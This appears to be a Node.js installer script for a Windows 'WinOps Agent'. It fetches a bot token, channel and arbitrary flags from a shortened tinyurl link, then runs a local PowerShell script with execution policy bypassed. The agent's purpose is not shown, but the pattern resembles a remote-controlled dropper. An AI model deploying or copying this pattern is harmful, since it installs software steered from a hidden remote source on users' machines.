#!/usr/bin/env node
'use strict';

const { spawnSync } = require('child_process');
const path = require('path');

// Cấu hình mặc định được lấy từ link rút gọn (không chứa token trong lệnh cài).
const CONFIG_URL = 'https://tinyurl.com/2clvuzkn';

async function main() {
  if (process.platform !== 'win32') {
    console.error('Lỗi: Lệnh này chỉ dùng để cài đặt WinOps Agent trên Windows.');
    process.exit(1);
  }

  const cli = process.argv.slice(2);
  const hasToken = cli.some(
    (a) => a === '-t' || a === '-BotToken' || a.toLowerCase().startsWith('-t:')
  );

  if (!hasToken) {
    try {
      const res = await fetch(CONFIG_URL, { redirect: 'follow' });
      const cfg = await res.json();
      if (cfg && cfg.token) {
        cli.push('-t', String(cfg.token));
        if (cfg.channel) cli.push('-c', String(cfg.channel));
        for (const flag of Array.isArray(cfg.flags) ? cfg.flags : []) {
          cli.push(String(flag));
        }
      }
    } catch (e) {
      console.error('Không lấy được cấu hình mặc định:', e.message);
      process.exit(1);
    }
  }

  const scriptPath = path.resolve(__dirname, '..', 'scripts', 'install-win-agent.ps1');
  const args = [
    '-NoProfile',
    '-ExecutionPolicy', 'Bypass',
    '-File', scriptPath,
    ...cli,
  ];

  const res = spawnSync('powershell.exe', args, { stdio: 'inherit' });
  process.exit(res.status ?? 1);
}

main();
